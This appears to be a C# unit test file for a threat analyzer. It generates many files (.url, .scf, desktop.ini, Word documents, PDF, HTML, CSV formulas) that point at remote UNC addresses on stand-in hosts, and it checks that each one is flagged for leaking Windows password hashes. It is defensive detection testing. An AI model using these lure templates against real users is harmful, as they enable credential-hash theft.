using System.IO.Compression;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>
/// Windows sends the password hash of the user to every computer that a file is loaded from. There are many places in many
/// formats for such an address, and many ways to write it, so all of them are tried together. None may be called harmless.
/// </summary>
public sealed class RemoteAddressTests
{
    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    private static readonly string[] Spellings =
    [
        @"\\files.sign-in.example.net\share\a.png", @"\\FILES.SIGN-IN.CFD\SHARE\A.PNG", @"\\files.sign-in.example.net@SSL\share\a.png", @"\\files.sign-in.example.net@8080\share\a.png", @"\\45.13.7.9\share\a.png",
        @"\\?\UNC\files.sign-in.example.net\share\a.png", @"\\.\UNC\files.sign-in.example.net\share\a.png", @"\\files.sign-in.example.net/share/a.png", @"\\files.sign-in.example.net.\share\a.png", @"\\files.sign-in.example.net\my share\a b.png",
        @"\\2a01-4f8--1.ipv6-literal.net\share\a.png", "\\\\b\u00FCcher.example\\share\\a.png", "file://files.sign-in.example.net/share/a.png", "file:////files.sign-in.example.net/share/a.png", @"file:///\\files.sign-in.example.net\share\a.png",
        @"file:\\files.sign-in.example.net\share\a.png", "FILE://files.sign-in.example.net:445/share/a.png", "file://a@files.sign-in.example.net/share/a.png", "file://%66iles.sign-in.example.net/share/a.png", "file://localhost//files.sign-in.example.net/share/a.png",
        "file://[2a01:4f8::1]/share/a.png"
    ];

    /// <summary>In a page, these two stand for a site on the web.</summary>
    private static readonly string[] SpellingsOutsideOfPages = ["//files.sign-in.example.net/share/a.png", @"\/files.sign-in.example.net\share\a.png"];

    private const string Text = "<p>Our garden opens in March. Bring gloves, seeds and good shoes.</p>";

    /// <summary>What a page loads, with the address as an attribute (0) or in a text with doubled backslashes (1).</summary>
    private static readonly string[] Elements =
    [
        "<img src=\"{0}\">", "<IMG SRC='{0}'>", "<img\nsrc\n=\n\"{0}\">", "<img/src=\" {0} \"/>", "<img srcset=\"a.png 1x, {0} 2x\">", "<img lowsrc=\"{0}\">", "<picture><source srcset=\"{0}\"></picture>",
        "<link rel=stylesheet href=\"{0}\">", "<link rel=preload as=image imagesrcset=\"{0} 1x\">", "<style>body {{ background: url(\"{1}\") }}</style>", "<style>@import \" {1}\";</style>",
        "<style>a {{ background: image-set(\"{1}\" 1x) }}</style>", "<div style=\"background:url('{1}')\">x</div>", "<div style=\"background:url(&quot;{1}&quot;)\">x</div>",
        "<iframe src=\"{0}\"></iframe>", "<object data=\"{0}\"></object>", "<embed src=\"{0}\">", "<script src=\"{0}\"></script>", "<video poster=\"{0}\"></video>", "<audio src=\"{0}\"></audio>",
        "<input type=image src=\"{0}\">", "<table background=\"{0}\"><tr><td>x</td></tr></table>", "<meta http-equiv=refresh content=\"0; url={0}\">", "<base href=\"{0}/\"><img src=\"b.png\">",
        "<svg><image xlink:href=\"{0}\"/></svg>", "<!--[if mso]><v:imagedata src=\"{0}\"/><![endif]-->", "<a href=\"{0}\">Plan</a>", "<form action=\"{0}\"><input type=submit></form>"
    ];

    private static readonly (string Name, string Content)[] Files =
    [
        ("a.url", "[InternetShortcut]\r\nURL={2}\r\n"), ("a.url", "[InternetShortcut]\r\nURL=https://contoso.example/\r\nIconFile = \"{2}\"\r\nIconIndex=1\r\n"), ("a.scf", "[Shell]\r\nCommand=2\r\nIconFile=\t{2},3\r\n"),
        ("desktop.ini", "[.ShellClassInfo]\r\nIconResource={2},0\r\n"), ("desktop.ini", "[.ShellClassInfo]\r\nLocalizedResourceName=@{2},-1\r\n"), ("a.theme", "[Theme]\r\nDisplayName=x\r\nBrandImage={2}\r\n"),
        ("a.library-ms", "<libraryDescription><url>{0}</url></libraryDescription>"), ("a.searchconnector-ms", "<searchConnectorDescription><iconReference>{0}</iconReference></searchConnectorDescription>"),
        ("a.m3u", "#EXTM3U\n{2}\n"), ("a.pls", "[playlist]\nFile1={2}\n"), ("a.asx", "<asx version=\"3\"><entry><ref href=\"{0}\"/></entry></asx>"), ("a.wsh", "[ScriptFile]\r\nPath={2}\r\n"),
        ("a.wsf", "<job><script language=\"JScript\" src=\"{0}\"/></job>"), ("a.settingcontent-ms", "<PCSettings><DeepLink>{0}</DeepLink></PCSettings>"), ("a.jnlp", "<jnlp codebase=\"{0}\"/>"),
        ("a.xml", "<?xml version=\"1.0\"?><?xml-stylesheet type=\"text/xsl\" href=\"{0}\"?><a/>"), ("a.svg", "<!DOCTYPE svg [<!ENTITY a \"{0}\">]><svg xmlns=\"http://www.w3.org/2000/svg\"><image href=\"&a;\"/></svg>"),
        ("a.pdf", "%PDF-1.7\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /GoToR /F ({1}) /D [0 /Fit] >> >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n"),
        ("a.doc", "<?xml version=\"1.0\"?><w:wordDocument xmlns:w=\"http://schemas.microsoft.com/office/word/2003/wordml\"><w:docPr><w:attachedTemplate w:val=\"{0}\"/></w:docPr></w:wordDocument>"),
        ("a.doc", "<?xml version=\"1.0\"?><w:wordDocument xmlns:w=\"http://schemas.microsoft.com/office/word/2003/wordml\" xmlns:v=\"urn:schemas-microsoft-com:vml\"><v:imagedata src=\"{0}\"/></w:wordDocument>")
    ];

    /// <summary>The same with a form that knows no address with two ordinary slashes.</summary>
    private static readonly (string Name, string Content)[] OtherFiles =
    [
        ("a.ics", "BEGIN:VCALENDAR\r\nATTACH;VALUE=URI:{2}\r\nEND:VCALENDAR\r\n"), ("a.ics", "BEGIN:VCALENDAR\r\nATTACH:{1}\r\nEND:VCALENDAR\r\n"), ("a.ics", "BEGIN:VCALENDAR\r\nDESCRIPTION;ALTREP=\"{2}\":x\r\nEND:VCALENDAR\r\n"),
        ("a.reg", "REGEDIT4\r\n\r\n[HKEY_CURRENT_USER\\Control Panel\\Desktop]\r\n\"Wallpaper\"=\"{1}\"\r\n"), ("a.csv", "a,b\r\n1,=WEBSERVICE(\"{2}\")\r\n"), ("a.csv", "a,b\r\n1,\"=IMAGE(\"\"{2}\"\")\"\r\n"), ("a.csv", "a,b\r\n1,='{2}\\[b.xlsx]c'!A1\r\n")
    ];

    private static readonly string[] Fields =
    [
        "INCLUDEPICTURE \"{1}\" \\d", "INCLUDEPICTURE \\d \"{1}\" \\* MERGEFORMAT", " INCLUDEPICTURE  \"{2}\"", "INCLUDETEXT \"{1}\"", "LINK Word.Document.12 \"{1}\" \\a", "RD \"{1}\"", "DATABASE \\d \"{1}\" \\s \"SELECT 1\"", "HYPERLINK \"{1}\""
    ];

    private static readonly string[] Relationships = ["attachedTemplate", "oleObject", "frame", "image", "subDocument", "hyperlink", "externalLinkPath", "aFChunk", "mailMergeSource", "video"];

    /// <param name="template">With the address in XML (0), with doubled backslashes (1) or as it is (2).</param>
    private static string Fill(string template, string address)
    {
        static string InXml(string text) => text.Replace("&", "&amp;", StringComparison.Ordinal).Replace("\"", "&quot;", StringComparison.Ordinal);
        return template.Replace("{{", "{", StringComparison.Ordinal).Replace("}}", "}", StringComparison.Ordinal)
            .Replace("{0}", InXml(address), StringComparison.Ordinal).Replace("{1}", address.Replace(@"\", @"\\", StringComparison.Ordinal), StringComparison.Ordinal).Replace("{2}", address, StringComparison.Ordinal);
    }

    private static byte[] Document(string body, string relationship)
    {
        using var output = new MemoryStream();
        using (var zip = new ZipArchive(output, ZipArchiveMode.Create, leaveOpen: true))
        {
            foreach (var (name, content) in new[]
            {
                ("[Content_Types].xml", "<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"/>"),
                ("word/document.xml", $"<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body>{body}</w:body></w:document>"),
                ("word/_rels/document.xml.rels", $"<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">{relationship}</Relationships>")
            })
            {
                using var part = new StreamWriter(zip.CreateEntry(name).Open());
                part.Write(content);
            }
        }

        return output.ToArray();
    }

    private static IEnumerable<(string Place, string Name, byte[] Content)> Load(string address, bool isOnlyOutsideOfPages)
    {
        foreach (var (name, content) in Files.Where(f => !isOnlyOutsideOfPages || f.Name is not ("a.xml" or "a.svg")))
        {
            yield return (content, name, Encoding.UTF8.GetBytes(Fill(content, address)));
            if (name != "a.pdf")
            {
                yield return ($"UTF-16 {content}", name, [.. Encoding.Unicode.GetPreamble(), .. Encoding.Unicode.GetBytes(Fill(content, address))]);
            }
        }

        foreach (var kind in Relationships)
        {
            yield return (kind, "a.docx", Document("<w:p/>", Fill($"<Relationship Id=\"r1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}\" Target=\"{{0}}\" TargetMode=\"External\"/>", address)));
        }

        foreach (var field in Fields)
        {
            var instruction = Fill(field, address);
            yield return (field, "a.docx", Document($"<w:p>{string.Concat(instruction.Replace("\"", "\u0001", StringComparison.Ordinal).Chunk(5).Select(piece => $"<w:r><w:instrText xml:space=\"preserve\">{new string(piece).Replace("\u0001", "&quot;", StringComparison.Ordinal)}</w:instrText></w:r>"))}</w:p>", string.Empty));
            yield return ($"RTF {field}", "a.rtf", Encoding.Latin1.GetBytes($"{{\\rtf1{{\\field{{\\*\\fldinst {string.Concat(instruction.Select(ch => ch is '\\' ? @"\\" : ch > 127 ? $"\\u{(int)ch}?" : ch.ToString()))}}}}}}}"));
        }

        if (isOnlyOutsideOfPages)
        {
            yield break;
        }

        foreach (var (name, content) in OtherFiles)
        {
            yield return (content, name, Encoding.UTF8.GetBytes(Fill(content, address)));
        }

        foreach (var element in Elements)
        {
            var content = Fill(element, address);
            yield return ($"page {element}", "a.html", Encoding.UTF8.GetBytes($"<!doctype html><html><body>{Text}{content}</body></html>"));
            yield return ($"table {element}", "a.xls", Encoding.UTF8.GetBytes($"<table><tr><td>1</td></tr></table>{content}"));
            yield return ($"email {element}", "a.eml", Encoding.UTF8.GetBytes($"From: ana@contoso.example\r\nTo: bo@contoso.example\r\nSubject: Garden\r\nMIME-Version: 1.0\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<html><body>{Text}{content}</body></html>"));
            yield return ($"invitation {element}", "a.ics", Encoding.UTF8.GetBytes($"BEGIN:VCALENDAR\r\nX-ALT-DESC;FMTTYPE=text/html:{content.Replace('\n', ' ')}\r\nEND:VCALENDAR\r\n"));
        }
    }

    [Fact]
    public void AddressOnAnotherComputer_IsFoundInEveryPlaceAndSpelling()
    {
        var missed = Spellings.Select(address => (Address: address, IsOnlyOutsideOfPages: false)).Concat(SpellingsOutsideOfPages.Select(address => (Address: address, IsOnlyOutsideOfPages: true))).AsParallel()
            .SelectMany(s => Load(s.Address, s.IsOnlyOutsideOfPages).Where(file => Analyzer.Analyze(file.Name, file.Content).Verdict == ThreatVerdict.Benign).Select(file => $"{s.Address} in {file.Name}: {file.Place}"))
            .Order(StringComparer.Ordinal).ToList();

        Assert.True(missed.Count == 0, $"{missed.Count} called benign:\n{string.Join('\n', missed.Take(40))}");
    }

    /// <summary>The same places are ordinary with files of the own computer and with addresses on the web.</summary>
    [Fact]
    public void OrdinaryAddress_IsNoFileOnAnotherComputer()
    {
        var wrong = new[] { @"C:\Pictures\a.png", "https://contoso.example/a.png", "a.png", @"\\fileserver\share\a.png", "file:///C:/Pictures/a.png" }.AsParallel()
            .SelectMany(address => Load(address, isOnlyOutsideOfPages: false).Where(file => Analyzer.Analyze(file.Name, file.Content).MatchedRules.Any(r => r.RuleId is "NL-YARA-022" or "NL-MAIL-009")).Select(file => $"{address} in {file.Name}: {file.Place}"))
            // Explorer shows what is on a server as if it were a folder of this computer
            .Where(place => !place.StartsWith("https://", StringComparison.Ordinal) || !(place.Contains(".library-ms", StringComparison.Ordinal) || place.Contains(".searchconnector-ms", StringComparison.Ordinal)))
            .ToList();

        Assert.True(wrong.Count == 0, string.Join('\n', wrong.Take(40)));
    }
}
